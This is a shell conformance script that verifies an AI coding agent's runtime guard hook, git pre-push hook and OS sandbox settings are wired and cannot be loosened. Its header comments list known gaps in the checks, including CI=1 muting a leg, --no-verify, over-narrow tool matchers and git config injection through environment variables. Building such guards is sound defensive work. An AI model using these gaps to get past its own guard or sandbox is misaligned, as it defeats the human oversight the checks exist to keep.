#!/bin/sh
# guard-wired.sh — verify the agent runtime guard is ACTUALLY wired in a project.
#
# The kit's runtime safety rests on the .claude/ PreToolUse guard hook. This check
# fails closed if the guard isn't wired, so a project — especially a brownfield repo
# with prod credentials already configured — cannot run agents unprotected. Run
# anytime; also invoked by inception-done.sh (the Inception gate). See docs/adoption/brownfield.md.
#
# Beyond presence, it STRUCTURALLY validates (via jq) that the PreToolUse hook whose
# command runs guard.sh has a matcher that ADMITS the mutating tools (Bash/Write/Edit/
# NotebookEdit). A matcher like "Read" would leave the guard DARK for mutating calls
# while still "mentioning" guard.sh — the false-green this check now closes. jq-absent
# is honest UNVERIFIED (exit 2), never a silent pass — matching verify.sh's three-state
# contract (and the guard hook itself requires jq, so jq-absent means the guard can't run).
#
# TWO INSTALL MODES (HOOK-INSTALL-RECURS-PER-SLICE, 2026-08-12). The second rung can be installed two
# ways, and this check certifies BOTH — neither is forced, and a fresh clone has neither:
#   * INSTALLED-COPY mode (the original): a copy at the default hooks dir, refreshed by hand whenever
#     `hooks/pre-push` moves. FRESH = the copy matches the tracked `HEAD:hooks/pre-push` blob.
#   * TRACKED-HOOKS mode: `core.hooksPath` points at the tree's OWN tracked `hooks/` directory, so
#     `hooks/pre-push` IS the live hook — one keystroke, no re-copy treadmill, no merge→re-copy gap.
#     FRESH is REDEFINED here: the worktree file must match `HEAD:hooks/pre-push`, so a DIRTY
#     working-tree hook (live code no PR diff shows) is this mode's stale face and REDs — in linked
#     worktrees too, where the kit's own engineer fan-out builds. A `core.hooksPath` pointing anywhere
#     ELSE stays D2's disclosed skip on an ADOPTER tree (husky/lefthook own their dir) but FAILs on a
#     KIT-SOURCE tree, where it means the rung was disarmed.
#
# B3 — THE SECOND RUNG (docs/architecture/2026-08-05-b3-rung-certifier-design.md). The
# `PreToolUse` guard above is the FIRST rung; the installed `.git/hooks/pre-push` git hook is the
# SECOND, and until this slice this check was BLIND to it — a tree could print `guard-wired: OK`
# while its push rung was absent, stale or fail-open (`GUARD-WIRED-BLIND-TO-GIT-HOOK-RUNG`,
# `STALE-INSTALLED-HOOK`). check_dir now also certifies: present, executable, core-resolvable
# (`.claude/hooks/guard-core.sh` exists) and FRESH — byte-identical to the *tracked HEAD* blob of
# `hooks/pre-push`, never the working-tree copy (which a partial checkout can gut; review round 1,
# REV M1 + SEC L1). The leg runs only on a QUALIFYING tree (adopter or kit-source markers present)
# and OUTSIDE CI (both disclosed N/A routes, never silent) — an unconditional assert would red the
# kit's own first-run-green CI proof. See the design doc for the full ladder, the N/A routes and
# the honest ceilings.
#
# --rung1-only: certify ONLY the three PreToolUse legs above (settings.json registration + matcher,
# guard.sh present + parses) — the second-rung git-hook leg is not evaluated at all (not even a
# disclosed N/A line). For a consumer (e.g. a harness adapter's command-guard native proof) whose
# claim is scoped to the PreToolUse dimension and must not be defeated by an unrelated git-hook
# staleness on an otherwise fully-wired tree.
#
# Honest ceilings (installation/freshness, never conduct — see the design doc §7 for the full list):
#   - proves presence/freshness, never that a human reads a refusal; --no-verify, arbitrary core
#     content, and a never-installed hook remain unprovable.
#   - the CI-keyed N/A is operator-forgeable (CI=1 locally mutes the leg) — disclosed in the N/A itself.
#   - linked-worktree freshness N/As (Δ6); a main worktree — including one relocated via
#     `--separate-git-dir` — takes the full ladder incl. freshness (review round 1, SEC M2).
#   - `[ -x ]` under root/noexec mounts can mislead.
#   - a foreign (unmarked) installed hook is preserved and reported OK, never judged.
#   - every git call this leg makes runs with GIT_DIR/GIT_COMMON_DIR/GIT_WORK_TREE/GIT_INDEX_FILE
#     AND the config-injection family GIT_CONFIG_COUNT/GIT_CONFIG_GLOBAL/GIT_CONFIG_SYSTEM/
#     GIT_CONFIG_NOSYSTEM/GIT_CONFIG/GIT_CONFIG_PARAMETERS stripped (review round 1, SEC HIGH-1;
#     B3 r3 MED-A widens the set; B3 r4 closes it) so ambient env cannot reroute the check onto a
#     different tree's git state, or inject a fake core.hooksPath via GIT_CONFIG_KEY_N/VALUE_N,
#     and manufacture a false verdict.
#   - one dependency this containment does NOT close: dynamically-named GIT_CONFIG_KEY_n/VALUE_n
#     (n = 0..GIT_CONFIG_COUNT-1) cannot be unset by name — but git only consults them at all when
#     GIT_CONFIG_COUNT is itself set (documented git contract, measured on git 2.48.1), and
#     GIT_CONFIG_COUNT IS in the stripped set above, so the dependent vars go inert with it. A
#     ceiling on git's own behavior, named rather than silently relied upon.
#   - HOME/XDG_CONFIG_HOME are deliberately NOT stripped: they carry the operator's REAL global
#     git config, which git also honors at push time from that same HOME — stripping them here
#     would make this check judge a config a push from this tree never actually uses, trading an
#     honest verdict for a sanitized one.
#
#   sh conformance/guard-wired.sh [project-dir]        (default: .)
#   sh conformance/guard-wired.sh --rung1-only [project-dir]
#   sh conformance/guard-wired.sh --selftest
#   sh conformance/guard-wired.sh --boundary-only [project-dir]   (the boundary leg alone, for `sparkwright doctor --boundary`; 0 / 1 / 2 UNVERIFIED)
#   sh conformance/guard-wired.sh --sandbox-enforce [project-dir]   (does the OS enforce the default
#     merged with the overlay? exit 3 = SKIP when the runtime cannot start here; see sandbox_enforce below)
# Beyond the guard, check_dir accepts the shipped default (the OS sandbox ON, with the Edit(...) denies still required; an
# explicit local `enabled: false` is a human opt-out and is accepted too). The optional deny-only overlay is the template
# templates/sandbox-overlay.settings.local.json (SWAS-462): it may add denies and pin tight values, and holds no key that grants.
# `_gw_overlay_grade` is a closed schema over it alone; on the kit's own tree the default merged with it must also pass the full
# grader and the tightness pin. An adopter's EFFECTIVE block (settings.json merged with settings.local.json) is graded as before.
# SWAS-354 (slice 352b): the agent boundary ON by default. A GRADER judges a settings document (sandbox on, read-deny paired with Read
# rules, only the two template names in allowRead, WebFetch denied, no sockets, no loopback bind, no wildcard host, no home in allowWrite,
# the write belt paired with Edit rules, no duplicate key); the committed .claude/settings.json is graded once it makes any boundary
# claim, and on a kit tree the PATCH LEG holds Q16: docs/patches/*.settings.patch touches only .claude/settings.json, applies, its result
# passes the grader and its sha256 is recorded in docs/plans or docs/reviews. See the block above `_gw_boundary_grade`.
# Exit: 0 = wired · 1 = NOT wired (dark) · 2 = UNVERIFIED (jq absent). POSIX sh; dash-clean.
set -eu

# Mutating tools the matcher MUST admit (mirror .claude/settings.json + guard.sh deny_if_mutating).
# guard.sh classifies mcp__* as mutating, so a matcher that omits the mcp__ branch (e.g. the older
# brownfield snippet) would leave the whole delete/deploy/exfil MCP class DARK — that must FAIL.
# TWO divergent MCP tokens (different server AND action) force a genuine mcp__* wildcard: an
# over-narrow matcher like mcp__server__.* or mcp__.*__action admits one but not the other -> FAIL.
MUTATING_TOOLS='Bash Write Edit NotebookEdit mcp__alpha__read mcp__beta__write'

# The ONE canonical fail-closed hook command (SWAS-316; docs/architecture/2026-10-18-guard-not-loaded-outside-root-design.md
# section 3.1 (a)). A readability test, then a blanket test on the exit code: when guard.sh cannot run (missing, unreadable,
# killed, or this shell's own 126/127) the call is BLOCKED with a stop line (exit 2) instead of proceeding, because a hook
# exit other than 0 or 2 is a non-blocking error. It must equal the shipped .claude/settings.json value and both brownfield
# fences, byte for byte. Single quotes inside it are spelled '\'' here. A change to it is a change to every shipped copy.
GW_CANON='[ -r "$CLAUDE_PROJECT_DIR/.claude/hooks/guard.sh" ] && sh "$CLAUDE_PROJECT_DIR/.claude/hooks/guard.sh" || { rc=$?; [ "$rc" = 2 ] || printf '\''%s\n'\'' "agent-guard: the guard hook did not return a decision (rc $rc) - blocked; stop and tell the human (usual cause: the session was not started in the repository root; see docs/operations/runtime-guards.md, Is the guard loaded?)" >&2; exit 2; }'

# _gw_canon_leg <project-dir> -> every PreToolUse hook command that runs guard.sh must equal GW_CANON. On the kit's own
# tree a gap is a FAIL (returns 1); on an adopter tree it is a loud WARN that prints the one-line hunk to apply (a FAIL would
# red every adopter at upgrade; the WARN repeats on every run until the hunk lands). Needs jq (the caller has confirmed it).
_gw_canon_leg() {
  _cl_s="$1/.claude/settings.json"
  _cl_bad=$(jq -r --arg c "$GW_CANON" '[.hooks.PreToolUse[]?.hooks[]? | (.command // "") | select(test("guard\\.sh")) | select(. != $c)] | length' "$_cl_s" 2>/dev/null) || _cl_bad=1
  case "$_cl_bad" in
    0) echo "PASS: every guard hook command is the canonical fail-closed command (a guard that cannot run blocks the call)"; return 0 ;;
  esac
  _cl_hunk=$(jq -n --arg c "$GW_CANON" '$c')
  if _gw_kitsource "$1"; then
    printf '%s\n' "FAIL: a PreToolUse hook command running guard.sh is not the canonical fail-closed command - when guard.sh cannot run, the tool call would PROCEED unguarded. Set it to: \"command\": $_cl_hunk"
    return 1
  fi
  printf '%s\n' "WARN: a PreToolUse hook command running guard.sh is not the canonical fail-closed command, so when guard.sh cannot run the tool call PROCEEDS unguarded (a SECURITY fix; see CHANGELOG.md). Apply this one line in $_cl_s, replacing the guard hook's \"command\" value:"
  printf '%s\n' "  \"command\": $_cl_hunk"
  return 0
}

# _gw_say <file> <fixed string> <what> -> 0 iff <file> carries the fixed string; else prints one FAIL line and returns 1.
_gw_say() {
  grep -qF -- "$2" "$1" 2>/dev/null && return 0
  printf '%s\n' "FAIL: $1 lacks $3"
  return 1
}

# _gw_dayone_text_leg <project-dir> -> GNL-D1, D2, D3 and D5 on the kit's own tree: the day-one text for the launch
# directory exists where a person or an agent reads it first. The wording is the contract, so each piece is a fixed
# string. Adopter: N/A (the files are the kit's own, and an adopter's CLAUDE.md is theirs).
_gw_dayone_text_leg() {
  _gw_kitsource "$1" || { echo "N/A: day-one launch-directory text lock - not a kit-source tree"; return 0; }
  _dn_f=0
  _dn_root="Start the session in this repository's root, not a parent or a subfolder"
  for _dn_c in CLAUDE.md AGENTS.md templates/PROJECT-CLAUDE-TEMPLATE.md; do
    _gw_say "$1/$_dn_c" "$_dn_root" "the section 1 launch-directory sentence (GNL-D1)" || _dn_f=1
  done
  for _dn_p in 'Start your agent session in the project root' 'subfolder' '/hooks' 'Setting sources'; do
    _gw_say "$1/START-HERE.md" "$_dn_p" "the launch-directory box: '$_dn_p' (GNL-D2)" || _dn_f=1
  done
  _dn_rg="$1/docs/operations/runtime-guards.md"
  _gw_say "$_dn_rg" '### Is the guard loaded? (the launch directory)' "the heading 'Is the guard loaded? (the launch directory)' (GNL-D3)" || _dn_f=1
  if grep -qF -- 'that is held by `guard-wired.sh` and the control-plane write deny' "$_dn_rg" 2>/dev/null; then
    printf '%s\n' "FAIL: $_dn_rg again claims a deleted or unrunnable guard.sh is held by guard-wired.sh and the write deny, which is false for a launch outside the root (GNL-D3)"; _dn_f=1
  fi
  _dn_pb="$1/docs/enterprise/platform-safety-boundary.md"
  _gw_say "$_dn_pb" 'allowManagedHooksOnly' "the managed-settings option allowManagedHooksOnly (GNL-D3)" || _dn_f=1
  _gw_say "$_dn_pb" 'Installing managed or user-level settings is a human or administrator act.' "the human-or-administrator sentence (GNL-D3)" || _dn_f=1
  _dn_cl="$1/CHANGELOG.md"
  _dn_json=$(jq -n --arg c "$GW_CANON" '$c')
  grep -qxF -- "$GW_CANON" "$_dn_cl" 2>/dev/null || { printf '%s\n' "FAIL: $_dn_cl carries no SECURITY entry with the canonical command as shell text (GNL-D5)"; _dn_f=1; }
  grep -qxF -- "\"command\": $_dn_json" "$_dn_cl" 2>/dev/null || { printf '%s\n' "FAIL: $_dn_cl carries no one-line hunk with the canonical command (GNL-D5)"; _dn_f=1; }
  grep -qF -- 'SECURITY: the Claude Code guard hook command' "$_dn_cl" 2>/dev/null || { printf '%s\n' "FAIL: $_dn_cl has no SECURITY entry for the hook command (GNL-D5)"; _dn_f=1; }
  [ "$_dn_f" -eq 0 ] || return 1
  echo "PASS: the day-one launch-directory text is in place (section 1, START-HERE, runtime-guards, platform boundary, CHANGELOG)"
  return 0
}

# The bite the entry-contract cap keeps over the measured region (agents-brief.sh, governed bump). A later slice that
# bumps the cap by a different bite edits this one number in the same PR.
# SWAS-301a (the retry wording, section 1 of every context document): the region shrank by 2 bytes (2673 to 2671) and
# EC_MAX_BYTES stayed at 2676, so the bite is 3 + 2 = 5.
GW_EC_BITE=5

# _gw_ec_bite_check <agents-brief output> -> GNL-D4: the cap equals the measured region plus GW_EC_BITE. Reads the line
# 'the entry contract measures N bytes (cap M)'. A missing line is a FAIL, never a pass.
_gw_ec_bite_check() {
  _ec_line=$(printf '%s\n' "$1" | grep -E 'the entry contract measures [0-9]+ bytes \(cap [0-9]+\)' | head -n1) || _ec_line=""
  _ec_n=$(printf '%s' "$_ec_line" | sed -n 's/.*measures \([0-9][0-9]*\) bytes.*/\1/p')
  _ec_m=$(printf '%s' "$_ec_line" | sed -n 's/.*(cap \([0-9][0-9]*\)).*/\1/p')
  if [ -z "$_ec_n" ] || [ -z "$_ec_m" ]; then
    echo "FAIL: could not read 'the entry contract measures N bytes (cap M)' from agents-brief.sh (GNL-D4)"; return 1
  fi
  if [ "$_ec_m" -eq $((_ec_n + GW_EC_BITE)) ]; then
    echo "PASS: EC_MAX_BYTES ($_ec_m) is the measured entry-contract region ($_ec_n) plus the $GW_EC_BITE-byte bite"; return 0
  fi
  echo "FAIL: EC_MAX_BYTES is $_ec_m but the entry-contract region measures $_ec_n; the governed bump sets it to measured plus $GW_EC_BITE = $((_ec_n + GW_EC_BITE)) (GNL-D4)"
  return 1
}

# _gw_ec_bite_leg <project-dir> -> GNL-D4 on the kit's own tree (runs agents-brief.sh there). Adopter: N/A.
_gw_ec_bite_leg() {
  _gw_kitsource "$1" || { echo "N/A: entry-contract cap bite lock - not a kit-source tree"; return 0; }
  [ -f "$1/conformance/agents-brief.sh" ] || { printf '%s\n' "FAIL: $1/conformance/agents-brief.sh missing from a kit tree (GNL-D4)"; return 1; }
  _eb_out=$(cd "$1" && sh conformance/agents-brief.sh 2>&1) || :
  _gw_ec_bite_check "$_eb_out"
}

# _gw_brownfield_leg <project-dir> -> on the kit's own tree, both guard-hook fences in docs/adoption/brownfield.md decode
# to GW_CANON byte for byte (FC-L2). The fence lines are one JSON object each, so each decodes with jq. Adopter: N/A.
_gw_brownfield_leg() {
  _gw_kitsource "$1" || { echo "N/A: brownfield fence lock - not a kit-source tree"; return 0; }
  _bf="$1/docs/adoption/brownfield.md"
  [ -f "$_bf" ] || { printf '%s\n' "FAIL: $_bf missing from a kit tree - its guard-hook fences cannot be locked"; return 1; }
  _bf_n=0; _bf_bad=0
  _bf_lines=$(grep -F '"type": "command"' "$_bf" | grep -F 'guard.sh') || _bf_lines=""
  _bf_ok=$(printf '%s\n' "$_bf_lines" | while IFS= read -r _bf_l; do
    [ -n "$_bf_l" ] || continue
    printf '%s\n' "$_bf_l" | sed 's/^[[:space:]]*//' | jq -e --arg c "$GW_CANON" '.command == $c' >/dev/null 2>&1 && echo ok || echo bad
  done)
  _bf_n=$(printf '%s\n' "$_bf_ok" | grep -c '^ok$') || _bf_n=0
  _bf_bad=$(printf '%s\n' "$_bf_ok" | grep -c '^bad$') || _bf_bad=0
  if [ "$_bf_n" -eq 2 ] && [ "$_bf_bad" -eq 0 ]; then
    echo "PASS: both brownfield guard-hook fences are the canonical fail-closed command"; return 0
  fi
  printf '%s\n' "FAIL: docs/adoption/brownfield.md must carry exactly two guard-hook fences, each the canonical fail-closed command byte for byte (found $_bf_n canonical, $_bf_bad not)"
  return 1
}

# The enforcement layer the OS sandbox must keep read-only to the agent's shell (design
# docs/architecture/2026-10-06-guard-cp-readonly-sandbox-design.md §5.1). The shipped denyWrite must be a
# SUPERSET of this; network.allowUnixSockets is optional (absent = the tight form, still wired).
SANDBOX_DENY_REQUIRED='./.claude ./hooks ./.kit ./.git/hooks ./.git/config ./.mcp.json ~/.gitconfig ~/.config/git ~/.zshrc ~/.zshenv ~/.zprofile ~/.bashrc ~/.bash_profile ~/.profile'

# The deny-only overlay (opt-in, SWAS-462): the shipped template an adopter copies to
# .claude/settings.local.json. Claude Code takes scalars from the higher-precedence scope (local over project)
# and CONCATENATES the filesystem arrays (its settings and sandboxing docs), so the effective block is the
# project's `sandbox` deep-merged with the local file's by this rule. _GW_DM mirrors it (the kit's own mirror of
# documented behaviour, not a run of Claude Code).
SANDBOX_OVERLAY_TEMPLATE='templates/sandbox-overlay.settings.local.json'
_GW_DM='def dm(a; b): a as $a | b as $b | if ($a|type)=="object" and ($b|type)=="object" then reduce ($b|keys_unsorted[]) as $k ($a; .[$k] = (if ($a|has($k)) then dm($a[$k]; $b[$k]) else $b[$k] end)) elif ($a|type)=="array" and ($b|type)=="array" then $a + $b else $b end;'

# _gw_merge_json <project settings.json> [<local settings.json>] -> stdout: the project JSON with `.sandbox`
# merged with the local file's `.sandbox`. jq is already confirmed present by the caller.
_gw_merge_json() {
  if [ -n "${2:-}" ] && [ -f "$2" ]; then
    jq -s "$_GW_DM"' . as $in | $in[0] | .sandbox = dm($in[0].sandbox // {}; $in[1].sandbox // {})' "$1" "$2"
  else
    jq . "$1"
  fi
}

# _gw_merge_clash <project settings.json> <local settings.json> -> 0 iff no value under the local file's `sandbox` has a DIFFERENT type from the
# project's value at the same path where the project's is a list or an object. _GW_DM concatenates lists and merges objects only when both sides
# agree; a scalar (or null, or a string) over a list would silently REPLACE it, dropping a deny, and the real merge is docs-stated, not measured.
_gw_merge_clash() {
  jq -s -e '.[0] as $p | .[1] as $l
    | if ($l | type) == "object" and ($l | has("sandbox")) then
        [ ({sandbox: $l.sandbox} | paths) as $q
          | (($p | getpath($q)) | type) as $pt | (($l | getpath($q)) | type) as $lt
          | select(($pt == "array" or $pt == "object") and $lt != $pt) ] | length == 0
      else true end' "$1" "$2" >/dev/null 2>&1
}

# _gw_edit_denies <settings.json> -> the Edit and Write tools are denied the enforcement layer, in EVERY profile.
_gw_edit_denies() {
  _ed_rc=0
  for _sl_r in 'Edit(/.claude/**)' 'Edit(/hooks/**)' 'Edit(/.kit/**)'; do
    jq -e --arg p "$_sl_r" 'any((.permissions.deny // [])[]?; . == $p)' "$1" >/dev/null 2>&1 \
      || { echo "FAIL: permissions.deny lacks $_sl_r — the Edit and Write tools can write that part of the enforcement layer"; _ed_rc=1; }
  done
  return "$_ed_rc"
}

# _gw_sandbox_keys <json-text> <label> -> PASS/FAIL lines for the sandbox's load-bearing keys, returns 1 on
# any gap. <json-text> is a settings document (the default merged with the overlay, or an adopter's effective merged settings).
_gw_sandbox_keys() {
  _sl_rc=0; _sk_j="$1"; _sk_l="$2"
  printf '%s\n' "$_sk_j" | jq -e '.sandbox.enabled == true' >/dev/null 2>&1 \
    || { echo "FAIL: sandbox.enabled is not true in $_sk_l — the OS layer under the guard is off [in $_sk_l]"; _sl_rc=1; }
  printf '%s\n' "$_sk_j" | jq -e '.sandbox.allowUnsandboxedCommands == false' >/dev/null 2>&1 \
    || { echo "FAIL: sandbox.allowUnsandboxedCommands is not false in $_sk_l — a command could opt out of the sandbox [in $_sk_l]"; _sl_rc=1; }
  printf '%s\n' "$_sk_j" | jq -e '.sandbox.autoAllowBashIfSandboxed == false' >/dev/null 2>&1 \
    || { echo "FAIL: sandbox.autoAllowBashIfSandboxed is not false in $_sk_l — sandboxed Bash would be auto-approved, skipping the permission prompt [in $_sk_l]"; _sl_rc=1; }
  printf '%s\n' "$_sk_j" | jq -e '(.sandbox // {}) | ((has("excludedCommands") | not) or (.excludedCommands == []))' >/dev/null 2>&1 \
    || { echo "FAIL: sandbox.excludedCommands is set in $_sk_l (it must be absent or exactly []; an empty string, an object or null is not an empty list) — those commands run outside the sandbox [in $_sk_l]"; _sl_rc=1; }
  printf '%s\n' "$_sk_j" | jq -e '(.sandbox.enableWeakerNestedSandbox // false) == false' >/dev/null 2>&1 \
    || { echo "FAIL: sandbox.enableWeakerNestedSandbox is true in $_sk_l — the sandbox runs in its weaker nested form [in $_sk_l]"; _sl_rc=1; }
  printf '%s\n' "$_sk_j" | jq -e '(.sandbox.network.allowAllUnixSockets // false) == false' >/dev/null 2>&1 \
    || { echo "FAIL: sandbox.network.allowAllUnixSockets is true in $_sk_l — every unix socket is reachable from the shell [in $_sk_l]"; _sl_rc=1; }
  for _sl_e in $SANDBOX_DENY_REQUIRED; do
    printf '%s\n' "$_sk_j" | jq -e --arg p "$_sl_e" 'any((.sandbox.filesystem.denyWrite // [])[]?; . == $p)' >/dev/null 2>&1 \
      || { echo "FAIL: sandbox.filesystem.denyWrite lacks $_sl_e in $_sk_l — that part of the enforcement layer is writable from the shell [in $_sk_l]"; _sl_rc=1; }
  done
  for _sl_t in /private/var/folders /var/folders; do
    printf '%s\n' "$_sk_j" | jq -e --arg p "$_sl_t" 'any((.sandbox.filesystem.allowWrite // [])[]?; . == $p)' >/dev/null 2>&1 \
      || { echo "FAIL: sandbox.filesystem.allowWrite lacks $_sl_t in $_sk_l — mktemp fails on macOS (it writes the per-user temp root, not TMPDIR) [in $_sk_l]"; _sl_rc=1; }
  done
  [ "$_sl_rc" -ne 0 ] || echo "PASS: $_sk_l: sandbox enabled, no opt-out or auto-approve, denyWrite covers the enforcement layer, allowWrite carries the macOS temp root [in $_sk_l]"
  return "$_sl_rc"
}

# _gw_sandbox_leg <project-dir> -> prints PASS/FAIL lines, returns 1 on any gap. jq is already confirmed present
# by the caller. The Edit denies are required in every profile. The shipped default has the OS sandbox ON; a
# pre-boundary settings file, or a local opt-out, has it off (`sandbox.enabled` false or no `sandbox` key) and passes
# here; when the EFFECTIVE block (settings.json merged with an adopter's settings.local.json) turns it on, the
# sandbox's load-bearing keys are checked on that block.
_gw_sandbox_leg() {
  _sg_rc=0; _sg_proj="$1/.claude/settings.json"; _sg_loc="$1/.claude/settings.local.json"
  _gw_edit_denies "$_sg_proj" || _sg_rc=1
  if [ -f "$_sg_loc" ] && ! jq -e . "$_sg_loc" >/dev/null 2>&1; then
    echo "FAIL: $_sg_loc is not valid JSON — the sandbox profile it sets cannot be read"; _sg_rc=1; _sg_loc=""
  fi
  if ! _sg_eff=$(_gw_merge_json "$_sg_proj" "$_sg_loc" 2>/dev/null); then
    echo "FAIL: could not merge the sandbox block of $_sg_proj with $_sg_loc"; return 1
  fi
  if printf '%s\n' "$_sg_eff" | jq -e '.sandbox.enabled == true' >/dev/null 2>&1; then
    _gw_sandbox_keys "$_sg_eff" "the effective sandbox block (settings.json merged with settings.local.json)" || _sg_rc=1
  else
    echo "PASS: the OS sandbox is off in the effective settings (the pre-boundary default, or a local opt-out); the guard hook and the Edit deny rules are the local layer, the optional deny-only overlay is $SANDBOX_OVERLAY_TEMPLATE"
  fi
  return "$_sg_rc"
}

# ── SWAS-462: the sandbox template is a DENY-ONLY OVERLAY ───────────────────────────────────────────────────────
# Design: docs/architecture/2026-11-07-sandbox-overlay-462-design.md. The overlay may add denies and pin tightening flags; it may hold no key
# that grants. Every array it holds is a deny array (arrays concatenate across scopes), so the merged block is the default plus more denies; every
# scalar it holds is pinned to its tight value (a local scalar wins), so no scalar can loosen the default. GW_OVERLAY_JQ is a CLOSED schema over
# the template ALONE: it prints one line per gap. $full = "1" adds the value pins, the list shapes and the required denyWrite rows; "0" is the
# KEY, CONTAINER-TYPE, LIST-SHAPE and present-scalar half (no required rows; the --sandbox-enforce pre-gate, which must not require the rows: its fixtures cut them on purpose).
# Every container must be an object (a null or a list REPLACES the default block and drops its denies). No apostrophe may appear in the program.
GW_OVERLAY_JQ='def val($d; $p): ($d | try getpath($p) catch null);
def hasp($d; $p): ($d | try (getpath($p[0:-1]) | type == "object" and has($p[-1])) catch false);
def badkeys($d; $p; $a): (val($d; $p)) as $o | if ($o | type) == "object" then ($o | keys_unsorted[] | select(. as $k | any($a[]; . == $k) | not) | ((($p + [.]) | join(".")) + " is not allowed in the overlay: it grants or weakens")) else empty end;
. as $d
| if ($d | type) != "object" then "the overlay must be a JSON object"
  else ([
    badkeys($d; []; ["sandbox", "permissions"]),
    (([["sandbox"], ["sandbox", "filesystem"], ["sandbox", "network"], ["permissions"]][]) as $p | select(hasp($d; $p) and ((val($d; $p) | type) != "object")) | (($p | join(".")) + " must be an object in the overlay (any other type replaces the default block and drops its denies)")),
    badkeys($d; ["sandbox"]; ["enabled", "failIfUnavailable", "autoAllowBashIfSandboxed", "allowUnsandboxedCommands", "filesystem", "network"]),
    badkeys($d; ["sandbox", "filesystem"]; ["denyRead", "denyWrite"]),
    badkeys($d; ["sandbox", "network"]; ["deniedDomains"]),
    badkeys($d; ["permissions"]; ["deny"]),
    (([["sandbox", "filesystem", "denyRead"], ["sandbox", "filesystem", "denyWrite"], ["sandbox", "network", "deniedDomains"], ["permissions", "deny"]][]) as $p | select(hasp($d; $p)) | val($d; $p) as $v | if (($v | type) != "array") or ($v | any(.[]; type != "string")) then (($p | join(".")) + " must be a list of strings in the overlay") else empty end)
  ] + (if $full != "1" then [
    (if hasp($d; ["sandbox", "enabled"]) and val($d; ["sandbox", "enabled"]) != true then "sandbox.enabled must be the boolean true in the overlay" else empty end),
    (if hasp($d; ["sandbox", "failIfUnavailable"]) and val($d; ["sandbox", "failIfUnavailable"]) != true then "sandbox.failIfUnavailable must be the boolean true in the overlay (the sandbox must refuse to start without its OS layer, never run unsandboxed)" else empty end),
    (if hasp($d; ["sandbox", "autoAllowBashIfSandboxed"]) and val($d; ["sandbox", "autoAllowBashIfSandboxed"]) != false then "sandbox.autoAllowBashIfSandboxed must be the boolean false in the overlay" else empty end),
    (if hasp($d; ["sandbox", "allowUnsandboxedCommands"]) and val($d; ["sandbox", "allowUnsandboxedCommands"]) != false then "sandbox.allowUnsandboxedCommands must be the boolean false in the overlay" else empty end)
  ] else [] end) + (if $full == "1" then [
    (if val($d; ["sandbox", "enabled"]) == true then empty else "sandbox.enabled must be the boolean true in the overlay" end),
    (if val($d; ["sandbox", "failIfUnavailable"]) == true then empty else "sandbox.failIfUnavailable must be the boolean true in the overlay (the sandbox must refuse to start without its OS layer, never run unsandboxed)" end),
    (if val($d; ["sandbox", "autoAllowBashIfSandboxed"]) == false then empty else "sandbox.autoAllowBashIfSandboxed must be the boolean false in the overlay" end),
    (if val($d; ["sandbox", "allowUnsandboxedCommands"]) == false then empty else "sandbox.allowUnsandboxedCommands must be the boolean false in the overlay" end),
    (([["sandbox", "filesystem", "denyRead"], ["sandbox", "filesystem", "denyWrite"]][]) as $p | val($d; $p) | select(type == "array") | .[] | select(type == "string" and (startswith("./**") or startswith("/**"))) | (($p | join(".")) + " entry " + . + " uses a form the sandbox does not bind (./** and /** never bind; a bare **/x or ~/x does)")),
    ($req[] as $r | select(((val($d; ["sandbox", "filesystem", "denyWrite"]) | if type == "array" then . else [] end) | any(.[]; . == $r)) | not) | ("sandbox.filesystem.denyWrite lacks " + $r + " in the overlay (that part of the enforcement layer would be writable from the shell)"))
  ] else [] end) | .[]) end
| gsub("[[:cntrl:]]"; "?")'

# _gw_overlay_grade <file> <label> <full|keys> -> one FAIL line per gap, returns 1 on any gap (or when the file cannot be read).
_gw_overlay_grade() {
  _og_req=$(jq -n '$ARGS.positional' --args $SANDBOX_DENY_REQUIRED 2>/dev/null) || { printf '%s\n' "FAIL: overlay: could not build the required denyWrite list"; return 1; }
  _og_full=0
  if [ "${3:-full}" = full ]; then _og_full=1; fi
  _og_out=$(jq -r --argjson req "$_og_req" --arg full "$_og_full" "$GW_OVERLAY_JQ" "$1" 2>/dev/null) || { printf '%s\n' "FAIL: overlay: the grader could not read $2"; return 1; }
  [ -n "$_og_out" ] || return 0
  printf '%s\n' "$_og_out" | while IFS= read -r _og_l; do printf '%s\n' "FAIL: overlay: $2: $_og_l"; done
  return 1
}

# The tightness pin (kit tree only): in the merged document every GRANTING list equals the default's, every DENY list is a superset of the default's,
# and no scalar differs from the default except failIfUnavailable becoming true. Input: jq -s over [default, merged].
GW_TIGHT_JQ='.[0] as $p | .[1] as $m
| [
    (([["sandbox", "filesystem", "allowWrite"], ["sandbox", "filesystem", "allowRead"], ["sandbox", "network", "allowedDomains"], ["sandbox", "network", "allowUnixSockets"], ["permissions", "allow"], ["permissions", "ask"]][]) as $g
      | select(($p | getpath($g)) != ($m | getpath($g)))
      | (($g | join(".")) + " differs from the default in the merged settings (a granting list must equal the default)")),
    (([["sandbox", "filesystem", "denyRead"], ["sandbox", "filesystem", "denyWrite"], ["sandbox", "network", "deniedDomains"], ["permissions", "deny"]][]) as $g
      | (($p | getpath($g)) // []) as $pv | (($m | getpath($g)) // []) as $mv
      | select((($mv | type) != "array") or (($pv | type) == "array" and any($pv[]; . as $x | any($mv[]; . == $x) | not)))
      | (($g | join(".")) + " in the merged settings lacks a row of the default (a deny list must be a superset)")),
    (((([$m | paths(type == "array")] + [$p | paths(type == "array")]) | unique) | map(select(.[0] == "sandbox" and all(.[]; type == "string"))))[] as $q
      | select(([["sandbox", "filesystem", "denyRead"], ["sandbox", "filesystem", "denyWrite"], ["sandbox", "network", "deniedDomains"]] | any(.[]; . == $q)) | not)
      | select((($p | try getpath($q) catch null) // "absent") != (($m | try getpath($q) catch null) // "absent"))
      | (($q | join(".")) + " differs from the default in the merged settings (any other sandbox list, such as excludedCommands, must equal the default)")),
    ((($m | [paths(type != "array" and type != "object")]) | map(select(all(.[]; type == "string"))))[] as $q
      | select(($p | getpath($q)) != ($m | getpath($q)))
      | select((($q == ["sandbox", "failIfUnavailable"]) and (($m | getpath($q)) == true)) | not)
      | (($q | join(".")) + " differs from the default in the merged settings (a scalar may differ only to its tight value)"))
  ] | .[]'

# _gw_tight_check <default settings.json> <merged settings file> -> FAIL lines and rc 1 on any gap.
_gw_tight_check() {
  _tt_out=$(jq -s -r "$GW_TIGHT_JQ" "$1" "$2" 2>/dev/null) || { printf '%s\n' "FAIL: tightness: the grader could not read the merged settings"; return 1; }
  [ -n "$_tt_out" ] || return 0
  printf '%s\n' "$_tt_out" | while IFS= read -r _tt_l; do printf '%s\n' "FAIL: tightness: $_tt_l"; done
  return 1
}

